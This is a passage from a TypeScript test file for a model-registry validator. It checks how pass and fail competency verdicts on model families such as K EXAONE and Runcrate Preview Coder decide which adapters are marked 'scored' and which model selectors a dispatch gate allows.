  expect(raw.competencyModelFamilies?.some(record => record.family === 'K EXAONE' && Object.hasOwn(record, 'competency'))).toBe(true);
  const validated = validateRegistry(raw);
  expect(validated.adapters.find(adapter => adapter.id === 'exaone')?.modelFamilies).toBe('scored');
  expect(validated.adapters.find(adapter => adapter.id === 'runcrate')?.modelFamilies).toBe('scored');
  expect(validated.modelFamilies?.find(record => record.family === 'K EXAONE')?.competency?.verdict).toBe('pass');

  // Round-trip publication with a competency-only record on a promoted migrated adapter (runcrate)
  // must restore modelFamilies: "scored" before adapterErrors validates against the shipped descriptor.
  const withRuncrateCompetency: Registry = {
    ...structuredClone(bundledRegistry),
    modelFamilies: [
      ...(bundledRegistry.modelFamilies ?? []),
      {
        family: 'Runcrate Preview Coder',
        competency: { suite: 'coding-v1', verdict: 'pass', checkedAt: '2026-12-12', route: 'runcrate' },
        context: { tokens: 262144, url: 'https://www.runcrate.ai/inference/free', checkedAt: '2026-12-12' }
      }
    ]
  };
  const promotedFeed = publishedCatalogRegistry(withRuncrateCompetency);
  const projectedPromoted = withCompetencyModelRecords(promotedFeed);
  expect(projectedPromoted.scoredCatalogAdapters).toContain('runcrate');
  const revalidatedPromoted = validateRegistry(JSON.parse(JSON.stringify(projectedPromoted)));
  expect(revalidatedPromoted.adapters.find(adapter => adapter.id === 'runcrate')?.modelFamilies).toBe('scored');
  expect(revalidatedPromoted.modelFamilies?.find(record => record.family === 'Runcrate Preview Coder')?.competency?.verdict).toBe('pass');

  // A failed EXAONE competency verdict must drop the legacy EXAONE family selector so
  // released v10 clients cannot select k-exaone even in experimental mode.
  const withFailedExaone: Registry = {
    ...structuredClone(bundledRegistry),
    modelFamilies: (bundledRegistry.modelFamilies ?? []).map(record => record.family === 'K EXAONE'
      ? { ...record, competency: { suite: 'coding-v1', verdict: 'fail', checkedAt: '2026-12-13', route: 'exaone' } }
      : record)
  };
  const projectedFailed = withCompetencyModelRecords(withFailedExaone);
  expect(projectedFailed.adapters.find(adapter => adapter.id === 'exaone')?.modelFamilies).toBe('scored');
  expect(projectedFailed.adapters.find(adapter => adapter.id === 'cheapllm')?.modelFamilies).toBe('scored');
  expect(projectedFailed.scoredCatalogAdapters).toEqual(['runcrate']);
  const { competencyModelFamilies: _failedComp, scoredCatalogAdapters: _failedScored, ...releasedFailedView } = JSON.parse(JSON.stringify(projectedFailed));
  const releasedFailed = validateRegistry(releasedFailedView);
  expect(releasedFailed.adapters.find(adapter => adapter.id === 'exaone')?.modelFamilies).toBe('scored');
  expect(dispatchGate.run({ allowExperimental: true }, () => catalogModelOrder('exaone', ['k-exaone'], releasedFailed))).toEqual([]);
  const decodedFailed = validateRegistry(JSON.parse(JSON.stringify(projectedFailed)));
  expect(decodedFailed.modelFamilies?.find(record => record.family === 'K EXAONE')?.competency?.verdict).toBe('fail');
  expect(dispatchGate.run({ allowExperimental: true }, () => catalogModelOrder('exaone', ['k-exaone'], decodedFailed))).toEqual([]);

  // A passing replacement family on EXAONE must drive the legacy v10 selector dynamically
  // while leaving mixed scored routes like cheapllm as "scored".
  const withReplacementExaone: Registry = {
    ...structuredClone(withFailedExaone),
    modelFamilies: [
      ...(withFailedExaone.modelFamilies ?? []),
      {
        family: 'K EXAONE Next',
        competency: { suite: 'coding-v1', verdict: 'pass', checkedAt: '2026-12-13', route: 'exaone' },
        context: { tokens: 1048576, url: 'https://docs.exaone.ai/en/docs/k-exaone', checkedAt: '2026-12-13' }
      }
    ]
  };
  const projectedReplacement = withCompetencyModelRecords(withReplacementExaone);
  expect(projectedReplacement.adapters.find(adapter => adapter.id === 'exaone')?.modelFamilies).toEqual(['K EXAONE Next']);
  expect(projectedReplacement.adapters.find(adapter => adapter.id === 'cheapllm')?.modelFamilies).toBe('scored');
  expect(projectedReplacement.scoredCatalogAdapters).toEqual(['runcrate', 'exaone']);
  const { competencyModelFamilies: _repComp, scoredCatalogAdapters: _repScored, ...releasedReplacementView } = JSON.parse(JSON.stringify(projectedReplacement));
  const releasedReplacement = validateRegistry(releasedReplacementView);
  expect(releasedReplacement.adapters.find(adapter => adapter.id === 'exaone')?.modelFamilies).toEqual(['K EXAONE Next']);
  expect(dispatchGate.run({ allowExperimental: true }, () => catalogModelOrder('exaone', ['k-exaone', 'k-exaone-next'], releasedReplacement))).toEqual(['k-exaone-next']);
  expect(dispatchGate.run({ allowExperimental: false }, () => catalogModelOrder('cheapllm', ['deepseek-v4.1-flash-1017', 'qwen4-35b-a3b'], releasedReplacement))).toEqual(['deepseek-v4.1-flash-1017']);
  const decodedReplacement = validateRegistry(JSON.parse(JSON.stringify(projectedReplacement)));
  expect(decodedReplacement.adapters.find(adapter => adapter.id === 'exaone')?.modelFamilies).toBe('scored');
  expect(dispatchGate.run({ allowExperimental: false }, () => catalogModelOrder('exaone', ['k-exaone', 'k-exaone-next'], decodedReplacement))).toEqual(['k-exaone-next']);
  expect(dispatchGate.run({ allowExperimental: false }, () => catalogModelOrder('cheapllm', ['deepseek-v4.1-flash-1017', 'qwen4-35b-a3b'], decodedReplacement))).toEqual(['deepseek-v4.1-flash-1017', 'qwen4-35b-a3b']);
});
